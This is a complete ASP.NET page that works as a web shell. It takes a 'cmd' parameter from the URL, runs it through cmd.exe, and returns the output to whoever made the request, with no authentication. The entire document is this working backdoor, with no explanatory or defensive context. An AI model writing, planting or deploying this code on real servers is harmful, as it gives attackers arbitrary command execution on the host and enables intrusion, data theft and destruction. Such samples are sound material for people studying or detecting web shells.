<%@ Page Language="C#" Debug="true" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string cmd = Request.QueryString["cmd"];
    if (!String.IsNullOrEmpty(cmd)) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + cmd;
        p.StartInfo.UseShellExecute = false;
        p.StartInfo.RedirectStandardOutput = true;
        p.Start();
        Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
    }
}
</script>
